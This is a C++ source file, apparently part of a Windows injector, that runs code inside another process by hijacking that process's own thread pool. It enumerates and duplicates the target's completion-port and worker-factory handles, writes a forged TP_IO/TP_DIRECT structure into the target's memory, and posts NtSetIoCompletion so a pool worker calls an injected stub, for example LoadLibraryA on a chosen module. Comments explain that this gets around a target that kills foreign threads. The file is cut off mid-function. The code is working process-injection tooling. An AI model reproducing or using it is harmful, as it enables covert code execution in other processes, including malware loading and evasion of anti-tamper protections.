// Entry dispatch through the target's own thread pool.
//
// This target terminates every thread we create (thread exit 0xc000029c, even for
// a stub that only stores one dword) and never delivers user APCs, because none of
// its threads sit in an alertable wait.  What it does honour is a completed I/O on
// one of its own completion ports, because that is serviced by a worker thread it
// already owns.  The technique is the reference project's (MappingDLL-main,
// Manual/injector.cpp, TpIo::DispatchFakeTpIo): find the pool and its port inside
// the target, plant a fake I/O object there, and post a completion so the pool
// calls the planted address.
//
// Everything here is discovery and one NtSetIoCompletion; the caller owns the stub
// page and the completion signalling.

#include "MSTpDispatch.h"

#include <windows.h>
#include <tlhelp32.h>

#include <algorithm>
#include <cstdint>
#include <cstring>
#include <vector>
#include "MSApiResolve.h"

namespace prismshade::windows {

void probe_worker_factories(DWORD pid);
bool dispatch_via_direct_tp(HANDLE process, DWORD pid, void *stub,
   std::uint64_t remotePage, std::uint64_t argument);

static char g_stageText[96] = "start";
static void set_stage2(const char *tag, long a, long b)
{
   // The direct TP_DIRECT attempt runs first and its failure tag is the useful one;
   // the factory pairing below would otherwise overwrite it with its own.
   if (g_stageText[0] == 't' && g_stageText[1] == 'p' && g_stageText[2] == '-'
      && !(tag[0] == 't' && tag[1] == 'p' && tag[2] == '-'))
      return;
   unsigned used = 0;
   for (const char *q = tag; *q && used < sizeof(g_stageText) - 1; ++q) g_stageText[used++] = *q;
   for (int i = 0; i < 2; ++i) {
      const long value = i == 0 ? a : b;
      // Every append keeps one byte for the terminator: a long tag plus two
      // numbers used to write the null one past the array.
      if (used < sizeof(g_stageText) - 1) g_stageText[used++] = ' ';
      bool negative = value < 0;
      unsigned long long magnitude = negative ? static_cast<unsigned long long>(-value)
                                             : static_cast<unsigned long long>(value);
      if (negative && used < sizeof(g_stageText) - 1) g_stageText[used++] = '-';
      char digits[24];
      int count = 0;
      if (magnitude == 0) digits[count++] = '0';
      while (magnitude != 0) { digits[count++] = static_cast<char>('0' + (magnitude % 10)); magnitude /= 10; }
      while (count > 0 && used < sizeof(g_stageText) - 1) g_stageText[used++] = digits[--count];
   }
   g_stageText[used] = 0;
}
const char *dispatch_stage() { return g_stageText; }



namespace {


constexpr ULONG kProcessHandleInformation = 51;
constexpr NTSTATUS kInfoLengthMismatch = static_cast<NTSTATUS>(0xC0000004L);
constexpr ULONG kWorkerFactoryBasicInformation = 7;
constexpr DWORD kIoCompletionModifyState = 0x0002;

using NtQueryInformationProcessFn = NTSTATUS(NTAPI *)(HANDLE, ULONG, PVOID, ULONG, PULONG);
using NtQueryInformationWorkerFactoryFn = NTSTATUS(NTAPI *)(HANDLE, ULONG, PVOID, ULONG, PULONG);
using NtQueryObjectFn = NTSTATUS(NTAPI *)(HANDLE, ULONG, PVOID, ULONG, PULONG);
using NtSetIoCompletionFn = NTSTATUS(NTAPI *)(HANDLE, PVOID, PVOID, NTSTATUS, ULONG_PTR);
using NtDuplicateObjectFn = NTSTATUS(NTAPI *)(HANDLE, HANDLE, HANDLE, PHANDLE, ACCESS_MASK,
   ULONG, ULONG);

template <class Fn>
Fn nt_api(const char *name)
{
   const HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
   if (!ntdll) return nullptr;
   return reinterpret_cast<Fn>(reinterpret_cast<void *>(GetProcAddress(ntdll, name)));
}

#pragma pack(push, 8)
struct HandleEntry {
   ULONG_PTR HandleValue;
   ULONG_PTR HandleCount;
   ULONG_PTR PointerCount;
   ACCESS_MASK GrantedAccess;
   ULONG ObjectTypeIndex;
   ULONG HandleAttributes;
   ULONG Reserved;
};

struct HandleSnapshot {
   ULONG_PTR NumberOfHandles;
   ULONG_PTR Reserved;
   HandleEntry Entries[1];
};

struct WorkerFactoryInfo {
   LARGE_INTEGER Timeout;
   LARGE_INTEGER RetryTimeout;
   LARGE_INTEGER IdleTimeout;
   BOOLEAN Paused;
   BOOLEAN TimerSet;
   BOOLEAN QueuedToExWorker;
   BOOLEAN MayCreate;
   BOOLEAN CreateInProgress;
   BOOLEAN InsertedIntoQueue;
   BOOLEAN Shutdown;
   ULONG BindingCount;
   ULONG ThreadMinimum;
   ULONG ThreadMaximum;
   ULONG PendingWorkerCount;
   ULONG WaitingWorkerCount;
   ULONG TotalWorkerCount;
   ULONG ReleaseCount;
   LONGLONG InfiniteWaitGoal;
   PVOID StartRoutine;
   PVOID StartParameter;
   HANDLE ProcessId;
   SIZE_T StackReserve;
   SIZE_T StackCommit;
   NTSTATUS LastThreadCreationStatus;
};

struct UnicodeView {
   USHORT Length;
   USHORT MaximumLength;
   ULONG Padding;
   PWSTR Buffer;
};
#pragma pack(pop)

static_assert(offsetof(HandleSnapshot, Entries) == 0x10, "handle snapshot header");
static_assert(sizeof(HandleEntry) == 0x28, "handle snapshot entry");
static_assert(offsetof(WorkerFactoryInfo, StartParameter) == 0x50, "worker factory start parameter");

struct Template {
   std::uint64_t vfuncs = 0;
   std::uint64_t directCallback = 0;
   bool ok = false;
};

bool query_handles(HANDLE process, std::vector<std::uint8_t> &out)
{
   const auto fn = nt_api<NtQueryInformationProcessFn>("NtQueryInformationProcess");
   if (!fn) return false;

   ULONG size = 0x20000;
   for (int attempt = 0; attempt < 12; ++attempt) {
      out.assign(size, 0);
      ULONG returned = 0;
      const NTSTATUS status = fn(process, kProcessHandleInformation, out.data(), size, &returned);
      if (status == kInfoLengthMismatch) {
         size = returned > size ? returned + 0x2000 : size * 2;
         continue;
      }
      if (status < 0) return false;
      return true;
   }
   return false;
}

std::size_t entry_count(const std::vector<std::uint8_t> &buffer)
{
   if (buffer.size() < offsetof(HandleSnapshot, Entries)) return 0;
   const auto *snapshot = reinterpret_cast<const HandleSnapshot *>(buffer.data());
   const std::size_t maximum =
      (buffer.size() - offsetof(HandleSnapshot, Entries)) / sizeof(HandleEntry);
   return snapshot->NumberOfHandles > maximum ? maximum : snapshot->NumberOfHandles;
}

bool local_type_name(HANDLE object, wchar_t *out, std::size_t count)
{
   const auto fn = nt_api<NtQueryObjectFn>("NtQueryObject");
   if (!fn || count < 2) return false;

   std::uint8_t buffer[0x400]{};
   if (fn(object, 2, buffer, sizeof(buffer), nullptr) < 0) return false;
   const auto *view = reinterpret_cast<const UnicodeView *>(buffer);
   if (!view->Buffer || view->Length == 0 || view->Length > 0x300) return false;
   if (static_cast<std::size_t>(view->Length) / 2 + 1 > count) return false;
   std::memcpy(out, view->Buffer, view->Length);
   out[view->Length / 2] = 0;
   return true;
}

int local_type_index(HANDLE handle)
{
   std::vector<std::uint8_t> buffer;
   if (!query_handles(GetCurrentProcess(), buffer)) return -1;
   const auto *snapshot = reinterpret_cast<const HandleSnapshot *>(buffer.data());
   const std::size_t count = entry_count(buffer);
   for (std::size_t i = 0; i < count; ++i) {
      if (snapshot->Entries[i].HandleValue == reinterpret_cast<ULONG_PTR>(handle))
         return static_cast<int>(snapshot->Entries[i].ObjectTypeIndex);
   }
   return -1;
}

bool snapshot_values(std::vector<ULONG_PTR> &out)
{
   out.clear();
   std::vector<std::uint8_t> buffer;
   if (!query_handles(GetCurrentProcess(), buffer)) return false;
   const auto *snapshot = reinterpret_cast<const HandleSnapshot *>(buffer.data());
   const std::size_t count = entry_count(buffer);
   for (std::size_t i = 0; i < count; ++i) out.push_back(snapshot->Entries[i].HandleValue);
   return true;
}

void NTAPI dummy_io_callback(PTP_CALLBACK_INSTANCE, PVOID, PVOID, ULONG, ULONG_PTR, PTP_IO) {}

// The pool object's layout is not documented, so a real one is created and the two
// function pointers are read out of it; the target's copy is found by adding the
// ntdll delta.
Template build_template(int &workerFactoryTypeIndex)
{
   workerFactoryTypeIndex = -1;
   Template result;

   std::vector<ULONG_PTR> before;
   snapshot_values(before);

   char directory[MAX_PATH]{};
   char path[MAX_PATH]{};
   GetTempPathA(MAX_PATH, directory);
   GetTempFileNameA(directory, "psx", 0, path);

   HANDLE file = CreateFileA(path, GENERIC_READ | GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS,
      FILE_ATTRIBUTE_TEMPORARY | FILE_FLAG_DELETE_ON_CLOSE | FILE_FLAG_OVERLAPPED, nullptr);
   if (file != INVALID_HANDLE_VALUE) {
      PTP_IO io = CreateThreadpoolIo(file, dummy_io_callback, nullptr, nullptr);
      if (io) {
         result.vfuncs = *reinterpret_cast<std::uint64_t *>(reinterpret_cast<std::uint8_t *>(io) + 0x08);
         result.directCallback =
            *reinterpret_cast<std::uint64_t *>(reinterpret_cast<std::uint8_t *>(io) + 0x100);
         result.ok = result.vfuncs != 0 && result.directCallback != 0;
         CloseThreadpoolIo(io);
      }
      CloseHandle(file);
   }

   // Type index comes from the same snapshot entry, not a second lookup.
   const auto scan_for_factory = [&]() {
      std::vector<std::uint8_t> buffer;
      if (!query_handles(GetCurrentProcess(), buffer)) return -1;
      const auto *snap = reinterpret_cast<const HandleSnapshot *>(buffer.data());
      const std::size_t total = entry_count(buffer);
      wchar_t name[128]{};
      // NtQueryObject can block on some object types, so each type index is
      // named once and every later handle of that type is recognised by it.
      std::vector<ULONG> named;
      for (std::size_t i = 0; i < total; ++i) {
         const ULONG type = snap->Entries[i].ObjectTypeIndex;
         if (std::find(named.begin(), named.end(), type) != named.end()) continue;
         named.push_back(type);
         const HANDLE value = reinterpret_cast<HANDLE>(snap->Entries[i].HandleValue);
         if (!local_type_name(value, name, 128)) continue;
         if (wcscmp(name, L"TpWorkerFactory") == 0)
            return static_cast<int>(type);
      }
      return -1;
   };

   workerFactoryTypeIndex = scan_for_factory();
   if (workerFactoryTypeIndex < 0) {
      // No threadpool I/O yet: create a plain pool and rescan.
      PTP_POOL extra = CreateThreadpool(nullptr);
      workerFactoryTypeIndex = scan_for_factory();
      if (extra) CloseThreadpool(extra);
   }

   return result;
}

std::uint64_t target_ntdll_base(DWORD pid)
{
   const HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPMODULE | TH32CS_SNAPMODULE32, pid);
   if (snapshot == INVALID_HANDLE_VALUE) return 0;

   MODULEENTRY32W module{};
   module.dwSize = sizeof(module);
   std::uint64_t base = 0;
   if (Module32FirstW(snapshot, &module)) {
      do {
         if (_wcsicmp(module.szModule, L"ntdll.dll") == 0) {
            base = reinterpret_cast<std::uint64_t>(module.modBaseAddr);
            break;
         }
      } while (Module32NextW(snapshot, &module));
   }
   CloseHandle(snapshot);
   return base;
}

HANDLE duplicate_port(HANDLE process, HANDLE port)
{
   HANDLE local = nullptr;
   if (DuplicateHandle(process, port, GetCurrentProcess(), &local, kIoCompletionModifyState,
          FALSE, 0))
      return local;
   if (DuplicateHandle(process, port, GetCurrentProcess(), &local, 0, FALSE,
          DUPLICATE_SAME_ACCESS))
      return local;
   return nullptr;
}

} // namespace

bool dispatch_via_thread_pool(HANDLE process, DWORD pid, void *stub,
   std::uint64_t remotePage, std::uint64_t argument)
{
   // Direct TP_DIRECT route first: it needs only a completion-port handle and a
   // writable page, no worker-factory query at all.  The factory basic-information
   // call refuses every buffer extent on this build (status 0xC0000004 at 8 bytes
   // through 2 KiB), so the pool pointer it would hand over is not reachable and
   // the pairing below cannot succeed.  This route sidesteps it: a TP_DIRECT whose
   // Callback is the stub, posted with NtSetIoCompletion on the port itself.
   if (dispatch_via_direct_tp(process, pid, stub, remotePage, argument)) return true;

   const auto setIo = nt_api<NtSetIoCompletionFn>("NtSetIoCompletion");
   const auto queryFactory =
      nt_api<NtQueryInformationWorkerFactoryFn>("NtQueryInformationWorkerFactory");
   set_stage2("no-api", 0, 0);
   if (!setIo || !queryFactory) return false;

   // Object type index of a completion port in this process.
   HANDLE probe = CreateIoCompletionPort(INVALID_HANDLE_VALUE, nullptr, 0, 1);
   set_stage2("no-probe", 0, 0);
   if (!probe) return false;
   const int ioTypeIndex = local_type_index(probe);
   CloseHandle(probe);
   set_stage2("no-io-type idx=", ioTypeIndex ? ioTypeIndex : 0, 0);
   if (ioTypeIndex < 0) return false;

   int workerFactoryTypeIndex = -1;
   const Template tpl = build_template(workerFactoryTypeIndex);
   set_stage2("no-template ok=", tpl.ok ? 1 : 0, workerFactoryTypeIndex);
   if (!tpl.ok || workerFactoryTypeIndex < 0) return false;

   const std::uint64_t localNtdll =
      reinterpret_cast<std::uint64_t>(GetModuleHandleW(L"ntdll.dll"));
   const std::uint64_t remoteNtdll = target_ntdll_base(pid);
   set_stage2("no-ntdll", static_cast<long>(localNtdll), static_cast<long>(remoteNtdll));
   if (!localNtdll || !remoteNtdll) return false;
   const auto ntdllDelta = static_cast<std::int64_t>(remoteNtdll - localNtdll);

   std::vector<std::uint8_t> handleBuffer;
   set_stage2("no-handles", 0, 0);
   if (!query_handles(process, handleBuffer)) return false;
   const auto *snapshot = reinterpret_cast<const HandleSnapshot *>(handleBuffer.data());
   const std::size_t count = entry_count(handleBuffer);

   std::vector<ULONG_PTR> ports;
   std::vector<ULONG_PTR> factories;
   for (std::size_t i = 0; i < count; ++i) {
      const int type = static_cast<int>(snapshot->Entries[i].ObjectTypeIndex);
      if (type == ioTypeIndex) ports.push_back(snapshot->Entries[i].HandleValue);
      else if (type == workerFactoryTypeIndex) factories.push_back(snapshot->Entries[i].HandleValue);
   }
   set_stage2("no-ports ports=", static_cast<long>(ports.size()), static_cast<long>(factories.size()));
   if (ports.empty() || factories.empty()) return false;

   std::uint64_t pool = 0;
   HANDLE portValue = nullptr;
   for (ULONG_PTR factoryValue : factories) {
      HANDLE factory = nullptr;
      if (!DuplicateHandle(process, reinterpret_cast<HANDLE>(factoryValue), GetCurrentProcess(),
             &factory, 0x0008 /* WORKER_FACTORY_QUERY_INFORMATION */, FALSE, 0)
         && !DuplicateHandle(process, reinterpret_cast<HANDLE>(factoryValue), GetCurrentProcess(),
            &factory, 0, FALSE, DUPLICATE_SAME_ACCESS))
         continue;

      WorkerFactoryInfo info{};
      const NTSTATUS status = queryFactory(factory, kWorkerFactoryBasicInformation, &info,
         sizeof(info), nullptr);
      CloseHandle(factory);
      if (status < 0) continue;

      const auto candidatePool = reinterpret_cast<std::uint64_t>(info.StartParameter);
      if (!candidatePool || (candidatePool & 7)) continue;

      // TP_POOL's completion port is not at one fixed offset on every build: the
      // 22:56 run found 31 ports and 5 factories and paired none of them because
      // +0x40 was empty on this one.  The pool is small, so it is read whole and
      // the offset that actually holds a port handle is measured instead of
      // assumed - and reported, so the next build can start from the number.
      std::uint8_t poolHead[0x200]{};
      if (!ReadProcessMemory(process, reinterpret_cast<LPCVOID>(candidatePool),
             poolHead, sizeof(poolHead), nullptr))
         continue;
      std::uint64_t candidatePort = 0;
      std::size_t portOffset = 0;
      for (std::size_t at = 0; at + sizeof(std::uint64_t) <= sizeof(poolHead); at += 8) {
         std::uint64_t value = 0;
         std::memcpy(&value, poolHead + at, sizeof(value));
         if (value == 0) continue;
         if (std::find(ports.begin(), ports.end(), static_cast<ULONG_PTR>(value))
            == ports.end())
            continue;
         candidatePort = value;
         portOffset = at;
         break;
      }
      if (!candidatePort) {
         set_stage2("no-pool-port pool=", static_cast<long>(candidatePool),
            static_cast<long>(ports.size()));
         continue;
      }
      set_stage2("pool-port-offset", static_cast<long>(portOffset),
         static_cast<long>(candidatePool));

      pool = candidatePool;
      portValue = reinterpret_cast<HANDLE>(static_cast<ULONG_PTR>(candidatePort));
      break;
   }
   set_stage2("no-pool pair", static_cast<long>(ports.size()), static_cast<long>(factories.size()));
   if (!pool || !portValue) return false;

   const HANDLE port = duplicate_port(process, portValue);
   set_stage2("no-port-dup", 0, 0);
   if (!port) return false;

   const std::uint64_t cave = remotePage;
   const auto selfAddress = [cave](std::size_t offset) { return cave + offset; };

   std::uint8_t fake[0x130]{};
   const auto put = [&fake](std::size_t offset, std::uint64_t value) {
      std::memcpy(fake + offset, &value, sizeof(value));
   };
   put(0x00, 2);
   put(0x08, static_cast<std::uint64_t>(tpl.vfuncs) + static_cast<std::uint64_t>(ntdllDelta));
   put(0x28, selfAddress(0x28));
   put(0x30, selfAddress(0x28));
   put(0x38, 1);
   put(0x50, reinterpret_cast<std::uint64_t>(stub));
   put(0x58, reinterpret_cast<std::uint64_t>(stub));
   put(0x90, pool);
   put(0x98, selfAddress(0x98));
   put(0xA0, selfAddress(0x98));
   put(0x100, static_cast<std::uint64_t>(tpl.directCallback) + static_cast<std::uint64_t>(ntdllDelta));
   put(0x118, 1);

   SIZE_T written = 0;
   if (!WriteProcessMemory(process,
          reinterpret_cast<LPVOID>(static_cast<ULONG_PTR>(cave)), fake, sizeof(fake), &written)
      || written != sizeof(fake)) {
      set_stage2("fake-write", 0, 0);
      CloseHandle(port);
      return false;
   }

   // The pool hands the completion key to the planted callback as its context
   // argument, so the caller can make the worker call `stub(argument)` with any
   // value -- a module path for LoadLibraryA, for instance -- instead of the
   // fake object's own address.
   const std::uint64_t context = argument != 0 ? argument : selfAddress(0xC8);
   const NTSTATUS posted = setIo(port,
      reinterpret_cast<PVOID>(static_cast<ULONG_PTR>(context)), stub, 0, 0);
   set_stage2(posted >= 0 ? "posted" : "post-failed", static_cast<long>(posted), 0);
   CloseHandle(port);
   return posted >= 0;
}

// Raw dump of NtQueryInformationWorkerFactory for every factory handle the target
// owns.  The info class and the buffer shape are the two things that differ
// between builds, and both are cheaper to read than to guess: class 0..9 is tried
// on a 0x100 buffer and every qword of every accepting class is printed, so the
// one that points at a printable page names itself.
void probe_worker_factories(DWORD pid)
{
   HANDLE process = OpenProcess(PROCESS_DUP_HANDLE | PROCESS_QUERY_INFORMATION
      | PROCESS_VM_READ, FALSE, pid);
   if (process == nullptr) { std::printf("POOL open-failed pid=%lu", pid); std::puts(""); return; }
   std::vector<std::uint8_t> handleBuffer;
   if (!query_handles(process, handleBuffer)) { std::puts("POOL no-handles"); return; }
   const auto *snapshot = reinterpret_cast<const HandleSnapshot *>(handleBuffer.data());
   const std::size_t count = entry_count(handleBuffer);
   HANDLE probe = CreateIoCompletionPort(INVALID_HANDLE_VALUE, nullptr, 0, 1);
   const int ioTypeIndex = probe != nullptr ? local_type_index(probe) : -1;
   if (probe != nullptr) CloseHandle(probe);
   int factoryType = -1;
   const Template tpl = build_template(factoryType);
   (void)tpl;
   std::printf("POOL io-type=%d factory-type=%d handles=%zu\n", ioTypeIndex, factoryType, count);
   std::vector<ULONG_PTR> ports;
   for (std::size_t i = 0; i < count; ++i)
      if (static_cast<int>(snapshot->Entries[i].ObjectTypeIndex) == ioTypeIndex)
         ports.push_back(snapshot->Entries[i].HandleValue);
   std::printf("POOL ports=%zu\n", ports.size());
   const auto queryFactory =
      nt_api<NtQueryInformationWorkerFactoryFn>("NtQueryInformationWorkerFactory");
   if (!queryFactory) { std::puts("POOL no-api"); return; }
   for (std::size_t i = 0; i < count; ++i) {
      if (static_cast<int>(snapshot->Entries[i].ObjectTypeIndex) != factoryType) continue;
      // WORKER_FACTORY_QUERY_INFORMATION (0x0008) is the right the query needs;
      // DUPLICATE_SAME_ACCESS copies whatever the target's handle happens to
      // carry, which on this client is not enough and every class comes back
      // refused with nothing printed.
      HANDLE factory = nullptr;
      DWORD dupError = 0;
      if (!DuplicateHandle(process,
             reinterpret_cast<HANDLE>(snapshot->Entries[i].HandleValue), GetCurrentProcess(),
             &factory, 0x0008, FALSE, 0)) {
         dupError = GetLastError();
         if (!DuplicateHandle(process,
                reinterpret_cast<HANDLE>(snapshot->Entries[i].HandleValue), GetCurrentProcess(),
                &factory, 0, FALSE, DUPLICATE_SAME_ACCESS)) {
            std::printf("POOL dup-failed handle=0x%llx err=%lu",
               static_cast<unsigned long long>(snapshot->Entries[i].HandleValue),
               static_cast<unsigned long>(dupError));
            std::puts("");
            continue;
         }
      }
      std::printf("POOL factory handle=0x%llx\n",
         static_cast<unsigned long long>(snapshot->Entries[i].HandleValue));
      // Class 7 is the one this build answers (length mismatch at 0x100), so the
      // buffer size is walked to the exact struct size it wants before anything
      // is printed - a mismatch says nothing about the fields.
      for (ULONG cls = 0; cls <= 9; ++cls) {
         // A zero-length call faults (it writes the length regardless), so the size
         // is walked from the small native struct upward instead.  Every refusal so
         // far has been LENGTH_MISMATCH, which means the class is right and only the
         // extent is unknown.
         static const ULONG sizes[] = {0x08, 0x10, 0x18, 0x20, 0x28, 0x30, 0x38,
            0x40, 0x48, 0x50, 0x58, 0x60, 0x68, 0x70, 0x80, 0x90, 0xA0, 0xC0,
            0xE0, 0x100, 0x140, 0x180, 0x200, 0x280, 0x300, 0x400, 0x800};
         std::uint8_t buffer[0x800]{};
         ULONG returned = 0;
         NTSTATUS status = static_cast<NTSTATUS>(0xC0000003L);
         ULONG usedSize = 0;
         for (ULONG size : sizes) {
            std::memset(buffer, 0, sizeof(buffer));
            returned = 0;
            status = queryFactory(factory, cls, buffer, size, &returned);
            if (status >= 0) { usedSize = size; break; }
            if (status != static_cast<NTSTATUS>(0xC0000004L)) break;
         }
         // Every class is printed, accepted or not: STATUS_INVALID_INFO_CLASS on
         // class 0 says nothing about which class this build actually answers.
         std::printf("POOL cls=%lu status=0x%lx size=0x%lx", static_cast<unsigned long>(cls),
            static_cast<unsigned long>(status), static_cast<unsigned long>(usedSize));
         std::puts("");
         if (status < 0) continue;
         std::uint64_t q[4]{};
         std::memcpy(q, buffer, sizeof(q));
         std::printf("POOL cls=%lu status=0x%lx ret=%lu q0=0x%llx q1=0x%llx q2=0x%llx q3=0x%llx",
            static_cast<unsigned long>(cls), static_cast<unsigned long>(status),
            static_cast<unsigned long>(returned),
            static_cast<unsigned long long>(q[0]), static_cast<unsigned long long>(q[1]),
            static_cast<unsigned long long>(q[2]), static_cast<unsigned long long>(q[3]));
         std::puts("");
         // Name the offset that actually holds a port handle, wherever it is.
         for (std::size_t at = 0; at + 8 <= sizeof(buffer); at += 8) {
            std::uint64_t value = 0;
            std::memcpy(&value, buffer + at, sizeof(value));
            if (value == 0 || (value & 7) != 0) continue;
            std::uint8_t head[0x200]{};
            if (!ReadProcessMemory(process, reinterpret_cast<LPCVOID>(
                   static_cast<ULONG_PTR>(value)), head, sizeof(head), nullptr))
               continue;
            for (std::size_t hit = 0; hit + 8 <= sizeof(head); hit += 8) {
               std::uint64_t candidate = 0;
               std::memcpy(&candidate, head + hit, sizeof(candidate));
               if (candidate == 0) continue;
               if (std::find(ports.begin(), ports.end(), static_cast<ULONG_PTR>(candidate))
                  == ports.end()) continue;
               std::printf("POOL port-holder cls=%lu pointer-at=0x%zx port-at=0x%zx ptr=0x%llx",
                  static_cast<unsigned long>(cls), at, hit,
                  static_cast<unsigned long long>(value));
               std::puts("");
            }
         }
      }
      CloseHandle(factory);
   }
}
// TP_DIRECT as the pool worker reads it: a TP_TASK header (callbacks pointer, NUMA
// fields, list entry), then the lock, the completion list, and the callback at
// +0x38 (xspyinj Dependencies/Thread/Thread.h).  The previous shape put the callback
// at +0, so even a correct port would have been dispatched as a task whose header
// was a code address.
constexpr std::size_t kTpDirectCallback = 0x38;
constexpr std::size_t kTpDirectSize = 0x48;

// Same page of work the port-pairing path needs, minus the worker factory: locate
// an IoCompletion handle by object type index, plant TP_DIRECT in a page we own in
// the target, and post.  Reference: xspyinj Dependencies/Thread/Thread.cpp, which
// duplicates every handle and sorts them by type name; the index is used here for
// the same reason, because this client will not answer OBJECT_TYPE_INFORMATION on a
// duplicated handle.
// One TP_DIRECT the target already owns, for its TP_TASK.Callbacks header.
// The shape: Callbacks (qword at +0) points into a module range, the lock at
// +0x20 is zero, the information list at +0x28 is self-pointed or valid, and
// the callback at +0x38 points into a module.  One word is taken, not a
// structure cloned.
// Module-range test for the callbacks-template scan: the session's user
// modules and their imports live at 64-bit addresses above 4 GB.
static bool tp_in_module_range(std::uint64_t value)
{
   return value >= 0x100000000ULL && value < 0x7FFFFFFFFFFFULL;
}

static void CALLBACK tp_io_noop(PTP_CALLBACK_INSTANCE, PVOID, PVOID overlapped,
   ULONG, ULONG_PTR, PTP_IO io)
{
   (void)overlapped;
   (void)io;
}

// The TP_TASK.Callbacks header the pool expects is a pointer to a static in
// ntdll, and ntdll's data section sits at the same address in every process
// of this boot.  A real threadpool IO owned by this process therefore carries
// the exact word the target's pool wants: find the TP_DIRECT inside it by the
// callback pointer this call passed, read its +0 word, done.  No guessing, no
// scan of the target.
static bool local_callbacks_template(std::uint64_t &callbacks)
{
   HANDLE file = CreateFileW(L"\\\\.\\NUL", GENERIC_READ,
      FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr, OPEN_EXISTING,
      FILE_FLAG_OVERLAPPED, nullptr);
   if (file == INVALID_HANDLE_VALUE) {
      std::printf("POOL direct template: no local file error=%lu\n", GetLastError());
      return false;
   }
   PTP_IO io = CreateThreadpoolIo(file, &tp_io_noop, nullptr, nullptr);
   if (io == nullptr) {
      std::printf("POOL direct template: no local io error=%lu\n", GetLastError());
      CloseHandle(file);
      return false;
   }
   auto *bytes = static_cast<const std::uint8_t *>(static_cast<const void *>(io));
   bool found = false;
   // Win11 puts the task-callbacks pointer at DIRECT+0x08, not +0x00: the
   // target's own TP_IO reads 1 at +0 (task packed fields), the ntdll static
   // at +0x08, and a self-pointed information list at +0x28 - the same layout
   // the planted direct uses.  The static is shared ntdll memory, so its
   // address is valid in the target verbatim.
   std::memcpy(&callbacks, bytes + 0x08, sizeof(callbacks));
   found = tp_in_module_range(callbacks);
   if (!found) {
      // Say what the structure actually holds so a miss names itself.
      std::printf("POOL direct template miss io=%p first:", static_cast<void *>(io));
      for (std::size_t offset = 0; offset < 0x80; offset += 8) {
         std::uint64_t value = 0;
         std::memcpy(&value, bytes + offset, sizeof(value));
         if (value == 0) continue;
         std::printf(" +%02zx=%016llx", offset,
            static_cast<unsigned long long>(value));
      }
      std::printf("\n");
      std::fflush(stdout);
   }
   CloseThreadpoolIo(io);
   CloseHandle(file);
   return found;
}

bool find_pool_callbacks_template(HANDLE process, std::uint64_t &callbacks)
{
   MEMORY_BASIC_INFORMATION info{};
   std::uintptr_t cursor = 0x10000;
   // Bounded: the first 2 GB of committed private RW space is where pool
   // assets live on every build measured, and the scan stops at the first hit.
   const std::uintptr_t ceiling = 0x80000000;
   std::vector<std::uint8_t> buffer(0x40);
   while (cursor < ceiling) {
      if (VirtualQueryEx(process, reinterpret_cast<LPCVOID>(cursor), &info,
             sizeof(info)) != sizeof(info)) break;
      const std::uintptr_t next = reinterpret_cast<std::uintptr_t>(info.BaseAddress)
         + info.RegionSize;
      const bool readable = info.State == MEM_COMMIT
         && (info.Protect & (PAGE_READWRITE | PAGE_WRITECOPY)) != 0
         && (info.Protect & (PAGE_GUARD | PAGE_NOACCESS)) == 0
         && info.Type == MEM_PRIVATE;
      if (readable && info.RegionSize >= kTpDirectSize) {
         std::uintptr_t at = reinterpret_cast<std::uintptr_t>(info.BaseAddress);
         const std::uintptr_t end = next - kTpDirectSize;
         for (; at < end; at += 8) {
            SIZE_T got = 0;
            if (!ReadProcessMemory(process, reinterpret_cast<LPCVOID>(at),
                   buffer.data(), 0x40, &got) || got != 0x40) break;
            const auto q = [&](std::size_t offset) {
               std::uint64_t value = 0;
               std::memcpy(&value, buffer.data() + offset, sizeof(value));
               return value;
            };
            const std::uint64_t taskCallbacks = q(0x00);
            const std::uint64_t lock = q(0x20);
            const std::uint64_t infoFlink = q(0x28);
            const std::uint64_t infoBlink = q(0x30);
            const std::uint64_t callback = q(0x38);
            if (tp_in_module_range(taskCallbacks) && lock == 0
                && tp_in_module_range(callback)
                && ((infoFlink == at + 0x28 && infoBlink == at + 0x28)
                   || (tp_in_module_range(infoFlink)
                      && tp_in_module_range(infoBlink)))) {
               callbacks = taskCallbacks;
               return true;
            }
         }
      }
      if (next <= cursor) break;
      cursor = next;
   }
   return false;
}

bool dispatch_via_direct_tp(HANDLE process, DWORD pid, void *stub,
   std::uint64_t remotePage, std::uint64_t argument)
{
   const auto setIo = nt_api<NtSetIoCompletionFn>("NtSetIoCompletion");
   if (!setIo) { set_stage2("tp-no-api", 0, 0); return false; }

   std::vector<std::uint8_t> handleBuffer;
   if (!query_handles(process, handleBuffer)) { set_stage2("tp-no-handles", 0, 0); return false; }
   const auto *snapshot = reinterpret_cast<const HandleSnapshot *>(handleBuffer.data());
   const std::size_t count = entry_count(handleBuffer);

   // One probe port for the type index, not one per handle: the index belongs to
   // the type table, so rebuilding it inside the scan meant 840 handle-table queries
   // for a 840-entry snapshot and answered the same thing each time.
   HANDLE localPort = CreateIoCompletionPort(INVALID_HANDLE_VALUE, nullptr, 0, 1);
   const int ioTypeIndex = localPort != nullptr ? local_type_index(localPort) : -1;
   if (localPort != nullptr) CloseHandle(localPort);

   std::vector<ULONG_PTR> matches;
   for (std::size_t i = 0; i < count && ioTypeIndex >= 0; ++i) {
      if (static_cast<int>(snapshot->Entries[i].ObjectTypeIndex) == ioTypeIndex)
         matches.push_back(snapshot->Entries[i].HandleValue);
   }

   // Duplication is where this route died.  manual_map_load_library opened the
   // target without PROCESS_DUP_HANDLE, so the scan matched 23 completion ports and
   // every DuplicateHandle failed; the failure was reported as "no port" because
   // the old loop skipped the candidate instead of remembering why.  The probe
   // command opens its own handle with that right, which is the only reason the
   // same snapshot duplicated the same handles there.
   std::vector<HANDLE> ports;
   DWORD dupError = 0;
   const auto collect = [&](HANDLE source, bool recordErrors) {
      for (ULONG_PTR value : matches) {
         HANDLE port = nullptr;
         if (DuplicateHandle(source, reinterpret_cast<HANDLE>(value), GetCurrentProcess(),
                &port, 0x0002 /* IO_COMPLETION_MODIFY_STATE */, FALSE, 0)
            || DuplicateHandle(source, reinterpret_cast<HANDLE>(value), GetCurrentProcess(),
               &port, 0, FALSE, DUPLICATE_SAME_ACCESS)) {
            ports.push_back(port);
            continue;
         }
         if (recordErrors && dupError == 0) dupError = GetLastError();
      }
   };
   collect(process, true);

   // Fallback for a caller that opened the target without the duplicate right: a
   // second handle with PROCESS_DUP_HANDLE duplicates out of the same table.
   bool reopened = false;
   if (ports.empty() && pid != 0) {
